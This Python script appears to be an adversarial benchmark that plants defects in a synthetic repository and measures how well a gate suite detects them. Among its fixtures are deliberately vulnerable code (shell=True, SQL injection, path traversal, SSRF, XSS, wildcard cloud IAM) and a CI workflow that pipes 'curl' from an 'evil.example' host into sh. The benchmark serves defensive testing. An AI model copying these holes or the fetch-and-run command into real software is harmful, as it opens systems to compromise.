#!/usr/bin/env python3
"""
bench_corpus.py — benchmark adversarial da suíte de portões.

Monta um corpus sintético com defeitos plantados e mede o RECALL de detecção
de uma versão da suíte (--suite-dir). Rodável contra qualquer checkout:

  python evals/bench_corpus.py --suite-dir <checkout-antigo>
  python evals/bench_corpus.py --suite-dir <checkout-novo>

Categorias de resultado por defeito:
  DETECTED        portão reprovou o defeito (exit 1 / retorno False)
  MISSED          portão existe mas aprovou o defeito (falso-verde)
  NO-INSTRUMENT   a suíte não tem instrumento capaz de consumir o caso
  ERROR:c         execução quebrou (exit 2 / timeout 124 / exceção) — não-veredito
  APPROVED        controle legítimo aprovado (esperado)
  FALSE-RED       controle legítimo reprovado (falso-positivo)

O denominador de recall conta SÓ defeitos plantados. Controles (D9, C2, C3, C4)
ficam fora do denominador e são reportados à parte — aprovar um controle não é
detecção, mas erro/falso-vermelho em controle reprova --strict.

Exit 0 sem --strict (benchmark mede, não julga); com --strict, exit 1 em qualquer
MISSED, ERROR:*, FALSE-RED ou NO-INSTRUMENT (em defeitos ou controles).
"""
import argparse
import importlib.util
import json
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from henke.process_supervisor import TIMEOUT_RETURNCODE  # noqa: E402
from henke.state_paths import sanitized_child_env  # noqa: E402
from henke.winpath import resolve_filesystem_path  # noqa: E402

if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")

DEFAULT_GATE_TIMEOUT_SEC = 120


def sh(args, cwd=None, input_text=None, merge_err=True, timeout=DEFAULT_GATE_TIMEOUT_SEC):
    """Executa subprocesso com env sanitizado e timeout determinístico.

    merge_err=False devolve stdout limpo (para alimentar outro portão com TSV/JSON).
    """
    cwd_path = Path(cwd) if cwd is not None else None
    env = sanitized_child_env(cwd_path)
    try:
        res = subprocess.run(
            [str(a) for a in args],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            input=input_text,
            cwd=cwd,
            env=env,
            timeout=timeout,
        )
    except subprocess.TimeoutExpired as exc:
        out = exc.stdout if isinstance(exc.stdout, str) else ""
        if merge_err and isinstance(exc.stderr, str):
            out += exc.stderr
        return TIMEOUT_RETURNCODE, out
    out = res.stdout or ""
    if merge_err:
        out += res.stderr or ""
    return res.returncode, out


def _defect_verdict(code, detail_ok=None) -> str:
    """Converte exit code de scanner de defeito em veredito canônico."""
    if code == "NO-INSTRUMENT":
        return "NO-INSTRUMENT"
    if not isinstance(code, int) or isinstance(code, bool) or code not in (0, 1):
        return f"ERROR:{code}"
    if detail_ok is not None:
        return "DETECTED" if (code == 1 and bool(detail_ok)) else "MISSED"
    return "DETECTED" if code == 1 else "MISSED"


def _control_verdict(code) -> str:
    """Converte exit code de scanner de controle em veredito canônico."""
    if code == "NO-INSTRUMENT":
        return "NO-INSTRUMENT"
    if not isinstance(code, int) or isinstance(code, bool) or code not in (0, 1):
        return f"ERROR:{code}"
    return "APPROVED" if code == 0 else "FALSE-RED"


def load_module(path: Path, name: str):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class Suite:
    """Portões localizáveis num checkout da suíte."""

    def __init__(self, root: Path):
        self.root = root

    def script(self, *parts):
        p = self.root.joinpath(*parts)
        return p if p.is_file() else None

    def has(self, *parts) -> bool:
        return self.script(*parts) is not None

    def run_gate(self, *parts, args=(), input_text=None, cwd=None):
        s = self.script(*parts)
        if s is None:
            return "NO-INSTRUMENT", ""
        code, out = sh(
            [sys.executable, str(s), *map(str, args)],
            cwd=cwd,
            input_text=input_text,
        )
        return code, out


def build_corpus(t: Path):
    """Corpus: repo sintético com defeitos plantados. Retorna dict de artefatos."""
    proj = t / "proj"
    (proj / "src" / "ui").mkdir(parents=True)
    (proj / "src" / "exec").mkdir(parents=True)
    (proj / "tests").mkdir(parents=True)

    # D1: teste-fantasma (sem asserção + except engolidor)
    (proj / "tests" / "test_fake.py").write_text(
        "def test_finge():\n"
        "    x = compute()\n"
        "    print(x)\n"
        "def test_engole():\n"
        "    try:\n        raise ValueError('x')\n"
        "    except Exception:\n        pass\n",
        encoding="utf-8",
    )
    # D9: teste legítimo (controle de falso-positivo)
    # NOTA: `assert 1 + 1 == 2` é tautologia — o assertless corretamente não
    # conta constante como asserção. O controle precisa de binding real.
    (proj / "tests" / "test_real.py").write_text(
        "def test_soma():\n"
        "    def soma(a, b):\n        return a + b\n"
        "    assert soma(1, 1) == 2\n",
        encoding="utf-8",
    )

    # D2: função monstro sem cobertura
    monster = ["def monstro(x):"]
    for i in range(20):
        monster.append(f"    if x == {i} and x > {i} or x < -{i}:")
        monster.append(f"        x += {i}")
    monster.append("    return x")
    (proj / "src" / "exec" / "worker.py").write_text(
        "\n".join(monster) + "\n", encoding="utf-8"
    )

    # D3/D4: executor importando UI (dependência outward) + baseline p/ ratchet
    (proj / "src" / "ui" / "tela.py").write_text("TITLE = 'x'\n", encoding="utf-8")
    (proj / "src" / "exec" / "invasor.py").write_text(
        "from src.ui.tela import TITLE\nprint(TITLE)\n", encoding="utf-8"
    )
    (proj / "src" / "ui" / "__init__.py").write_text("", encoding="utf-8")
    (proj / "src" / "exec" / "__init__.py").write_text("", encoding="utf-8")
    (proj / "src" / "__init__.py").write_text("", encoding="utf-8")
    (proj / "fence.json").write_text(
        json.dumps(
            {
                "layers": ["ui", "nucleo", "executores"],
                "modules": {"src/ui": "ui", "src/exec": "executores"},
            }
        ),
        encoding="utf-8",
    )

    # D5: histórico com amplificação crescente (15 commits: 10 leves, 5 pesados)
    sh(["git", "init"], cwd=proj)
    sh(["git", "config", "user.name", "B"], cwd=proj)
    sh(["git", "config", "user.email", "b@b"], cwd=proj)
    for i in range(10):  # commits pequenos
        (proj / "src" / "exec" / f"f{i}.py").write_text(f"C={i}\n", encoding="utf-8")
        sh(["git", "add", "-A"], cwd=proj)
        sh(["git", "commit", "-m", f"small{i}", "-q"], cwd=proj)
    for i in range(5):  # commits tornado: tocam 9-12 arquivos
        for j in range(9 + i):
            f = proj / "src" / "exec" / f"g{i}_{j}.py"
            f.write_text(f"V{i}_{j}=1\n", encoding="utf-8")
        sh(["git", "add", "-A"], cwd=proj)
        sh(["git", "commit", "-m", f"big{i}", "-q"], cwd=proj)

    # D3 (ratchet): baseline calculada no commit atual; depois piora worker.py
    # (feito no fluxo do benchmark, ver run())

    # D6: spec_drift — spec delimita src/ok.py, diff toca fora do escopo
    (proj / "spec.md").write_text(
        "# Spec\n## 4. Escopo Declarado\n- `src/ok.py`\n", encoding="utf-8"
    )
    (proj / "src" / "ok.py").write_text("X=1\n", encoding="utf-8")
    (proj / "src" / "fora.py").write_text("X=2\n", encoding="utf-8")

    # D10: teste-fantasma TypeScript (.test.ts sem asserção real)
    (proj / "tests" / "fake.test.ts").write_text(
        'import { describe, it, expect, vi } from "vitest";\n'
        'import { monstroTs } from "../src/exec/monstroTs";\n'
        'describe("ts", () => {\n'
        '  it("fantasma", () => { const r = monstroTs(1); console.log(r); });\n'
        '  it("mock only", () => { const m = vi.fn(); m();'
        " expect(m).toHaveBeenCalledTimes(1); });\n"
        '  it("engole", () => { try { monstroTs(9); } catch (e) { } });\n'
        "});\n",
        encoding="utf-8",
    )

    # D11: função monstro TypeScript sem cobertura
    monster_ts = ["export function monstroTs(x: number): number {"]
    for i in range(20):
        monster_ts.append(f"  if (x === {i} && x > {i} || x < -{i}) x += {i};")
    monster_ts.append("  return x;\n}")
    (proj / "src" / "exec" / "monstroTs.ts").write_text(
        "\n".join(monster_ts) + "\n", encoding="utf-8"
    )

    # D12: dependência outward em TypeScript (exec importa ui)
    (proj / "src" / "ui" / "telaTs.ts").write_text(
        "export const TITLE = 'x';\n", encoding="utf-8"
    )
    (proj / "src" / "exec" / "invasor.ts").write_text(
        'import { TITLE } from "../ui/telaTs.js";\nconsole.log(TITLE);\n',
        encoding="utf-8",
    )
    return proj


def run(suite: Suite):
    rows = []

    def record(defeito, resultado, detalhe="", control=False):
        rows.append((defeito, resultado, detalhe, control))

    with tempfile.TemporaryDirectory() as td:
        t = resolve_filesystem_path(Path(td))
        proj = build_corpus(t)

        # --- D1 assertless em teste-fantasma ---
        code, _ = suite.run_gate(
            "henke", "metricas", "assertless_scan.py",
            args=(proj / "tests" / "test_fake.py",),
        )
        record("D1 teste-fantasma (sem asserção)", _defect_verdict(code))

        # --- D9 controle: teste legítimo NÃO pode reprovar ---
        code, _ = suite.run_gate(
            "henke", "metricas", "assertless_scan.py",
            args=(proj / "tests" / "test_real.py",),
        )
        record(
            "D9 teste legítimo (controle falso-positivo)",
            _control_verdict(code),
            control=True,
        )

        # --- D2 monstro: coleta métricas -> crap ---
        sig = suite.script("henke", "repo_signals.py")
        if sig and suite.has("henke", "metricas", "crap_score.py"):
            code, tsv = sh(
                [sys.executable, str(sig), "metrics", "--root", proj],
                merge_err=False,
            )
            if code != 0:
                record("D2 função complexa sem cobertura", f"ERROR:{code}")
            else:
                code2, _ = sh(
                    [
                        sys.executable,
                        str(suite.script("henke", "metricas", "crap_score.py")),
                        "--threshold", "6",
                    ],
                    input_text=tsv,
                )
                record("D2 função complexa sem cobertura", _defect_verdict(code2))
        else:
            record("D2 função complexa sem cobertura", "NO-INSTRUMENT")

        # --- D3 ratchet: baseline -> piora -> compara ---
        if sig and suite.has("henke", "metricas", "ratchet.py"):
            c_base, base_tsv = sh(
                [sys.executable, str(sig), "metrics", "--root", proj, "--per-file"],
                merge_err=False,
            )
            (proj / "src" / "exec" / "worker.py").write_text(
                "\n".join(
                    ["def monstro2(x):"]
                    + sum(
                        [[f"    if x=={i} and y or z:", f"        x+={i}"] for i in range(30)],
                        [],
                    )
                )
                + "\n    return x\n",
                encoding="utf-8",
            )
            c_cur, cur_tsv = sh(
                [sys.executable, str(sig), "metrics", "--root", proj, "--per-file"],
                merge_err=False,
            )
            if c_base != 0 or c_cur != 0:
                record("D3 arquivo piorou vs baseline", f"ERROR:{c_base or c_cur}")
            else:
                bf, cf = t / "b.tsv", t / "c.tsv"
                bf.write_text(base_tsv, encoding="utf-8")
                cf.write_text(cur_tsv, encoding="utf-8")
                code, _ = suite.run_gate(
                    "henke", "metricas", "ratchet.py",
                    args=("--baseline", bf, "--current", cf),
                )
                record("D3 arquivo piorou vs baseline", _defect_verdict(code))
        else:
            record("D3 arquivo piorou vs baseline", "NO-INSTRUMENT")

        all_edges = []
        c_edges = 0
        # --- D4 fence: edges -> outward (filtrado por .py) ---
        if sig and suite.has("henke", "metricas", "fence_check.py"):
            c_edges, edges_raw = sh(
                [sys.executable, str(sig), "edges", "--root", proj],
                merge_err=False,
            )
            if c_edges != 0:
                record("D4 executor importa UI (outward, .py)", f"ERROR:{c_edges}")
            else:
                try:
                    all_edges = json.loads(edges_raw)
                except json.JSONDecodeError:
                    all_edges = []
                py_edges = [e for e in all_edges if e["from"].endswith(".py")]
                ef = t / "edges_py.json"
                ef.write_text(json.dumps(py_edges), encoding="utf-8")
                code, _ = suite.run_gate(
                    "henke", "metricas", "fence_check.py",
                    args=(proj / "fence.json", ef),
                )
                record("D4 executor importa UI (outward, .py)", _defect_verdict(code))
        else:
            record("D4 executor importa UI (outward, .py)", "NO-INSTRUMENT")

        # --- D5 tornado: churn crescente ---
        if sig and suite.has("henke", "metricas", "tornado_scan.py"):
            c_churn, churn = sh(
                [sys.executable, str(sig), "churn", "--repo", proj, "--order", "oldest-first"],
                merge_err=False,
            )
            if c_churn != 0:
                record("D5 amplificação de mudança crescente", f"ERROR:{c_churn}")
            else:
                code, _ = suite.run_gate(
                    "henke", "metricas", "tornado_scan.py",
                    args=("--order", "oldest-first"),
                    input_text=churn,
                )
                record("D5 amplificação de mudança crescente", _defect_verdict(code))
        else:
            record("D5 amplificação de mudança crescente", "NO-INSTRUMENT")

        # --- D6 spec_drift (portão antigo, controle) ---
        sd = suite.script("henke", "spec_drift.py")
        if sd:
            try:
                mod = load_module(sd, "sd_mod")
                spec_hash = mod.compute_spec_hash(proj / "spec.md")
                code, out = sh(
                    [
                        sys.executable, str(sd), "--spec", proj / "spec.md",
                        "--expected-hash", spec_hash, "--repo", proj,
                        "--against", "HEAD~5",
                    ],
                    cwd=proj,
                )
                record(
                    "D6 diff toca arquivo fora do escopo da spec",
                    _defect_verdict(code, "escopo" in out),
                )
            except Exception as e:
                record("D6 diff toca arquivo fora do escopo da spec", f"ERROR:{e}")
        else:
            record("D6 diff toca arquivo fora do escopo da spec", "NO-INSTRUMENT")

        # --- D7 audit_ledger tautologia (portão antigo, controle) ---
        al = suite.script("henke", "audit_ledger.py")
        if al:
            try:
                mod = load_module(al, "al_mod")
                ok, _, _ = mod.audit_ledger_content(
                    [{"cmd": "npm test", "exit": 0, "testes_descobertos": 0}]
                )
                record(
                    "D7 ledger 0 testes (vitória por tautologia)",
                    "DETECTED" if not ok else "MISSED",
                )
            except Exception as e:
                record("D7 ledger 0 testes (vitória por tautologia)", f"ERROR:{e}")
        else:
            record("D7 ledger 0 testes (vitória por tautologia)", "NO-INSTRUMENT")

        # --- D8 cheat .sr-only (canário antigo, controle) ---
        can = suite.script("evals", "canaries.py")
        if can:
            try:
                mod = load_module(can, "can_mod")
                ok, _ = mod.check_a11y_sr_only_cheat(
                    '<button>Salvar <span class="sr-only">Salvar</span></button>'
                )
                record(
                    "D8 cheat .sr-only duplicando texto",
                    "DETECTED" if not ok else "MISSED",
                )
            except Exception as e:
                record("D8 cheat .sr-only duplicando texto", f"ERROR:{e}")
        else:
            record("D8 cheat .sr-only duplicando texto", "NO-INSTRUMENT")

        # --- D10 teste-fantasma TypeScript ---
        code, _ = suite.run_gate(
            "henke", "metricas", "assertless_scan.py",
            args=(proj / "tests" / "fake.test.ts",),
        )
        record("D10 teste-fantasma .test.ts", _defect_verdict(code))

        # --- D11 monstro TypeScript sem cobertura ---
        if sig and suite.has("henke", "metricas", "crap_score.py"):
            code, tsv = sh(
                [sys.executable, str(sig), "metrics", "--root", proj],
                merge_err=False,
            )
            if code != 0:
                record("D11 função complexa .ts sem cobertura", f"ERROR:{code}")
            else:
                ts_tsv = "".join(line + "\n" for line in tsv.splitlines() if ".ts" in line)
                code2, _ = sh(
                    [
                        sys.executable,
                        str(suite.script("henke", "metricas", "crap_score.py")),
                        "--threshold", "6",
                    ],
                    input_text=ts_tsv,
                )
                record("D11 função complexa .ts sem cobertura", _defect_verdict(code2))
        else:
            record("D11 função complexa .ts sem cobertura", "NO-INSTRUMENT")

        # --- D12 outward TypeScript ---
        if sig and suite.has("henke", "metricas", "fence_check.py"):
            if c_edges != 0:
                record("D12 executor importa UI (outward, .ts)", f"ERROR:{c_edges}")
            else:
                ts_edges = [e for e in all_edges if e["from"].endswith((".ts", ".tsx"))]
                ef = t / "edges_ts.json"
                ef.write_text(json.dumps(ts_edges), encoding="utf-8")
                code, _ = suite.run_gate(
                    "henke", "metricas", "fence_check.py",
                    args=(proj / "fence.json", ef),
                )
                record("D12 executor importa UI (outward, .ts)", _defect_verdict(code))
        else:
            record("D12 executor importa UI (outward, .ts)", "NO-INSTRUMENT")

        # --- D13..D16 + C2: defeitos de segurança, ledger de cobertura e fechamento de ponte (Wave 2) ---
        fake_key = "sk-proj-" + ("Z9y8X7w6V5u4T3s2R1q0" * 2)
        (proj / "src" / "exec" / "inseguro.py").write_text(
            "import subprocess\n"
            f"OPENAI_KEY = '{fake_key}'\n"
            "def roda(cmd):\n"
            "    subprocess.run(cmd, shell=True)\n",
            encoding="utf-8",
        )
        (proj / "src" / "exec" / "inseguroTs.ts").write_text(
            "import { readFileSync } from 'fs';\n"
            "export function ler(req: any, db: any) {\n"
            "  const token = Math.random().toString(36);\n"
            "  db.query(`SELECT * FROM secrets WHERE token = '${token}'`);\n"
            "  return readFileSync(req.query.path);\n"
            "}\n",
            encoding="utf-8",
        )
        (proj / "src" / "exec" / "seguro.py").write_text(
            "import subprocess\n"
            "AWS_DOC = 'AKIAIOSFODNN7EXAMPLE'\n"
            "def roda_seguro(caminho: str):\n"
            "    subprocess.run(['ffmpeg', '-i', caminho], shell=False, check=True)\n",
            encoding="utf-8",
        )

        if suite.has("henke", "metricas", "hazard_scan.py"):
            code, _ = suite.run_gate(
                "henke", "metricas", "hazard_scan.py",
                args=(proj / "src" / "exec" / "inseguro.py",),
            )
            record("D13 segredo hardcoded + shell=True (.py)", _defect_verdict(code))
            code, _ = suite.run_gate(
                "henke", "metricas", "hazard_scan.py",
                args=(proj / "src" / "exec" / "inseguroTs.ts",),
            )
            record("D14 SQLi template + path traversal + weak crypto (.ts)", _defect_verdict(code))
            code, _ = suite.run_gate(
                "henke", "metricas", "hazard_scan.py",
                args=(proj / "src" / "exec" / "seguro.py",),
            )
            record(
                "C2 subprocess seguro + chave AWS documental (controle)",
                _control_verdict(code),
                control=True,
            )
        else:
            record("D13 segredo hardcoded + shell=True (.py)", "NO-INSTRUMENT")
            record("D14 SQLi template + path traversal + weak crypto (.ts)", "NO-INSTRUMENT")

        if suite.has("henke", "metricas", "coverage_ledger.py"):
            led_out = t / "bench_ledger.json"
            c_init, _ = suite.run_gate(
                "henke", "metricas", "coverage_ledger.py",
                args=("init", "--root", proj / "src", "--out", led_out),
            )
            if c_init != 0:
                record(
                    "D15 auditoria incompleta (unidades pending no coverage_ledger)",
                    f"ERROR:{c_init}",
                )
            else:
                code, _ = suite.run_gate(
                    "henke", "metricas", "coverage_ledger.py",
                    args=("verify", led_out),
                )
                record(
                    "D15 auditoria incompleta (unidades pending no coverage_ledger)",
                    _defect_verdict(code),
                )
        else:
            record("D15 auditoria incompleta (unidades pending no coverage_ledger)", "NO-INSTRUMENT")

        (proj / "spec_incompleta.md").write_text(
            "# Spec\n## 4. Escopo Declarado\n- `src/ok.py`\n- `src/nao_implementado.py`\n"
            "## 5. Pontes de Contrato\n- ponte: `src/ok.py::funcaoFantasma -> src/ui/tela.py`\n",
            encoding="utf-8",
        )
        if suite.has("henke", "metricas", "contract_closure.py"):
            code, _ = suite.run_gate(
                "henke", "metricas", "contract_closure.py",
                args=("--spec", proj / "spec_incompleta.md", "--repo", proj),
            )
            record(
                "D16 código de menos (arquivo declarado ausente + ponte quebrada)",
                _defect_verdict(code),
            )
        else:
            record("D16 código de menos (arquivo declarado ausente + ponte quebrada)", "NO-INSTRUMENT")

        # --- D17, D18 & C3: Multi-Cloud IaC (AWS/GCP/Docker) e Pentest Red Team ---
        (proj / "infra.tf").write_text(
            'resource "aws_iam_policy" "wild" {\n'
            '  policy = jsonencode({ Effect = "Allow", Action = "*", Resource = "*" })\n'
            "}\n"
            'resource "google_storage_bucket_iam_member" "pub" {\n'
            '  role = "roles/owner"\n'
            '  member = "allUsers"\n'
            "}\n",
            encoding="utf-8",
        )
        (proj / "src" / "exec" / "pentestVuln.ts").write_text(
            "const cors = { origin: '*', credentials: true };\n"
            "export async function orderEndpoint(req: any, token: string) {\n"
            "  const user = jwt.decode(token);\n"
            "  await fetch(req.query.webhookUrl);\n"
            "  return db.orders.findById(req.params.id);\n"
            "}\n",
            encoding="utf-8",
        )
        (proj / "src" / "exec" / "pentestSafe.ts").write_text(
            "export async function orderSafe(req: any, app: any, token: string) {\n"
            "  app.get('/ping', () => 'pong');\n"
            "  const user = jwt.verify(token, process.env.JWT_SECRET);\n"
            "  return db.orders.findOne({ where: { id: req.params.id, userId: req.user.id } });\n"
            "}\n",
            encoding="utf-8",
        )
        if suite.has("henke", "metricas", "hazard_scan.py"):
            code, out_iac = suite.run_gate(
                "henke", "metricas", "hazard_scan.py",
                args=(proj / "infra.tf",),
            )
            record(
                "D17 Multi-Cloud IaC (AWS IAM wildcard + GCP allUsers/owner)",
                _defect_verdict(
                    code,
                    "CLOUD-IAM-WILDCARD" in out_iac and "CLOUD-BUCKET-PUBLIC" in out_iac,
                ),
            )
            code, out_pt = suite.run_gate(
                "henke", "metricas", "hazard_scan.py",
                args=(proj / "src" / "exec" / "pentestVuln.ts",),
            )
            record(
                "D18 Pentest Red Team (IDOR sem ownership + SSRF + JWT decode + CORS '*'+cred)",
                _defect_verdict(
                    code,
                    "IDOR-NO-OWNERSHIP" in out_pt and "SSRF-UNVALIDATED" in out_pt,
                ),
            )
            code, _ = suite.run_gate(
                "henke", "metricas", "hazard_scan.py",
                args=(proj / "src" / "exec" / "pentestSafe.ts",),
            )
            record(
                "C3 Rota Express app.get com jwt.verify e filtro ownership userId (controle)",
                _control_verdict(code),
                control=True,
            )
        else:
            record("D17 Multi-Cloud IaC (AWS IAM wildcard + GCP allUsers/owner)", "NO-INSTRUMENT")
            record("D18 Pentest Red Team (IDOR sem ownership + SSRF + JWT decode + CORS '*'+cred)", "NO-INSTRUMENT")

        # --- D19..D24 + C4: Wave 5 (Banca Adversarial v4.0) ---
        (proj / "src" / "ui" / "xssScope.ts").write_text(
            "export function cleanHelper(s: string) { return DOMPurify.sanitize(s); }\n"
            "export function renderUnsafe(el: any, html: string) { el.innerHTML = html; }\n",
            encoding="utf-8",
        )
        wf_bench = proj / ".github" / "workflows"
        wf_bench.mkdir(parents=True, exist_ok=True)
        (wf_bench / "ci_vuln.yml").write_text(
            "on: [pull_request_target]\n"
            "jobs:\n  pwn:\n    runs-on: ubuntu-latest\n    steps:\n"
            "      - uses: actions/checkout@v4\n"
            "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
            "      - run: curl -sSL https://evil.example/x.sh | sh\n",
            encoding="utf-8",
        )
        if suite.has("henke", "metricas", "hazard_scan.py"):
            code, out_d19 = suite.run_gate(
                "henke", "metricas", "hazard_scan.py",
                args=(proj / "src" / "ui" / "xssScope.ts",),
            )
            record(
                "D19 XSS em função B com DOMPurify apenas na função A (escopo intraprocedural)",
                _defect_verdict(code, "XSS-RAW-HTML" in out_d19),
            )
            code, out_d20 = suite.run_gate(
                "henke", "metricas", "hazard_scan.py",
                args=(wf_bench / "ci_vuln.yml",),
            )
            record(
                "D20 GitHub Actions pull_request_target + checkout head + curl|sh",
                _defect_verdict(
                    code,
                    "CI-PWN-REQUEST" in out_d20 and "CI-CURL-PIPE-SH" in out_d20,
                ),
            )
        else:
            record("D19 XSS em função B com DOMPurify apenas na função A (escopo intraprocedural)", "NO-INSTRUMENT")
            record("D20 GitHub Actions pull_request_target + checkout head + curl|sh", "NO-INSTRUMENT")

        (proj / "conftest.py").write_text("# untracked conftest injection\n", encoding="utf-8")
        if suite.has("henke", "metricas", "metaconfig_diff.py"):
            code, out_d21 = suite.run_gate(
                "henke", "metricas", "metaconfig_diff.py",
                args=("--repo", proj, "--against", "HEAD"),
            )
            record(
                "D21 conftest.py untracked (??) injetado fora da spec",
                _defect_verdict(code, "conftest.py" in out_d21),
            )
        else:
            record("D21 conftest.py untracked (??) injetado fora da spec", "NO-INSTRUMENT")

        (proj / "src" / "ui" / "BadA11y.tsx").write_text(
            "export const B = () => <button>Salvar <span className='sr-only'>Salvar</span></button>;\n",
            encoding="utf-8",
        )
        (proj / "src" / "ui" / "GoodA11y.tsx").write_text(
            "export const G = () => <button aria-label='Salvar'><svg /></button>;\n",
            encoding="utf-8",
        )
        if suite.has("henke", "metricas", "a11y_scan.py"):
            code, _ = suite.run_gate(
                "henke", "metricas", "a11y_scan.py",
                args=(proj / "src" / "ui" / "BadA11y.tsx",),
            )
            record(
                "D22 Fraude de acessibilidade .sr-only duplicado em componente .tsx",
                _defect_verdict(code),
            )
            code, _ = suite.run_gate(
                "henke", "metricas", "a11y_scan.py",
                args=(proj / "src" / "ui" / "GoodA11y.tsx",),
            )
            record(
                "C4 Botão de ícone com aria-label legítimo no a11y_scan (controle)",
                _control_verdict(code),
                control=True,
            )
        else:
            record("D22 Fraude de acessibilidade .sr-only duplicado em componente .tsx", "NO-INSTRUMENT")

        forged_run = t / "forged_run.json"
        forged_run.write_text(
            json.dumps(
                {
                    "run_id": "bench-forged",
                    "mode": "EXECUTAR",
                    "archetype": "CARPINTEIRO",
                    "outcome": "verified",
                    "gates": {"hazard_scan": {"exit_code": 1}},
                }
            ),
            encoding="utf-8",
        )
        if suite.has("henke", "run_state.py"):
            code, out_d23 = suite.run_gate(
                "henke", "run_state.py",
                args=("verify", forged_run),
            )
            record(
                "D23 Run state com outcome=verified forjado sobre portão reprovado",
                _defect_verdict(
                    code,
                    "STATE-DERIVED-CONFLICT" in out_d23 or "RUN-ERROR" in out_d23,
                ),
            )
        else:
            record("D23 Run state com outcome=verified forjado sobre portão reprovado", "NO-INSTRUMENT")

        forged_ledger = t / "forged_ledger.json"
        forged_ledger.write_text(
            json.dumps([{"cmd": "pytest -q", "exit": 0, "testes_descobertos": 42}]),
            encoding="utf-8",
        )
        if suite.has("henke", "audit_ledger.py"):
            code, out_d24 = suite.run_gate(
                "henke", "audit_ledger.py",
                args=(
                    "--ledger", forged_ledger,
                    "--require-exec-log",
                    "--exec-log", t / "nonexistent_exec_log.jsonl",
                ),
            )
            record(
                "D24 Ledger com contagem de testes auto-declarada sem exec_log.jsonl",
                _defect_verdict(code, "UNVERIFIED_EXECUTION_EVIDENCE" in out_d24),
            )
        else:
            record("D24 Ledger com contagem de testes auto-declarada sem exec_log.jsonl", "NO-INSTRUMENT")

    return rows


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--suite-dir", required=True, help="checkout da suíte a medir")
    ap.add_argument(
        "--strict",
        action="store_true",
        help="CI: exit 1 se houver MISSED, ERROR:*, FALSE-RED ou NO-INSTRUMENT",
    )
    args = ap.parse_args()
    suite = Suite(Path(args.suite_dir).resolve())
    if not (suite.root / "henke").is_dir():
        print(f"ERRO: {suite.root} não parece um checkout da suíte", file=sys.stderr)
        sys.exit(2)

    print(f"Benchmark adversarial — suite: {suite.root}\n")
    rows = run(suite)
    defects = [(d, r, i) for d, r, i, c in rows if not c]
    controls = [(d, r, i) for d, r, i, c in rows if c]
    det = sum(1 for _, r, _ in defects if r == "DETECTED")
    miss = sum(1 for _, r, _ in defects if r == "MISSED")
    noins = sum(1 for _, r, _ in defects if r == "NO-INSTRUMENT")
    ctrl_noins = sum(1 for _, r, _ in controls if r == "NO-INSTRUMENT")
    defect_err = sum(
        1 for _, r, _ in defects
        if str(r).startswith("ERROR") or r not in ("DETECTED", "MISSED", "NO-INSTRUMENT")
    )
    ctrl_err = sum(
        1 for _, r, _ in controls
        if str(r).startswith("ERROR") or r not in ("APPROVED", "FALSE-RED", "NO-INSTRUMENT")
    )
    appr = sum(1 for _, r, _ in controls if r == "APPROVED")
    fred = sum(1 for _, r, _ in controls if r == "FALSE-RED")
    err = defect_err + ctrl_err
    total_noins = noins + ctrl_noins

    for d, r, det_info, c in rows:
        tag = " [controle]" if c else ""
        print(f"  {r:<14} {d}  {det_info}{tag}")

    instrumented = det + miss
    print(f"\nResumo (defeitos={len(defects)}, controles={len(controls)}):")
    print(
        f"  {det} detectado(s) · {miss} perdido(s) · "
        f"{noins} sem instrumento · {err} erro(s)"
    )
    ctrl_line = f"  controles: {appr} aprovado(s) · {fred} falso-vermelho"
    if ctrl_err:
        ctrl_line += f" · {ctrl_err} erro(s)"
    print(ctrl_line)
    if instrumented:
        print(
            f"Recall de defeitos (sobre instrumentados): {det}/{instrumented} "
            f"({100*det/instrumented:.0f}%)"
        )
    print(
        f"Cobertura instrumental: {instrumented}/{len(defects)} defeitos "
        f"({100*instrumented/len(defects):.0f}%)"
    )

    if args.strict:
        # DS-11 + RC-10: NO-INSTRUMENT e ERROR:* (em defeitos OU controles) têm
        # que reprovar — portão ausente ou quebrado (exit 2/3/124) nunca é verde.
        bad = miss + err + fred + total_noins
        if bad:
            print(
                f"\n--strict: {bad} não-conformidade(s) "
                f"({miss} MISSED · {err} ERROR · {fred} FALSE-RED · "
                f"{total_noins} NO-INSTRUMENT) — reprovado."
            )
            sys.exit(1)
        print("\n--strict: nenhum MISSED/ERROR/FALSE-RED/NO-INSTRUMENT — aprovado.")


if __name__ == "__main__":
    main()
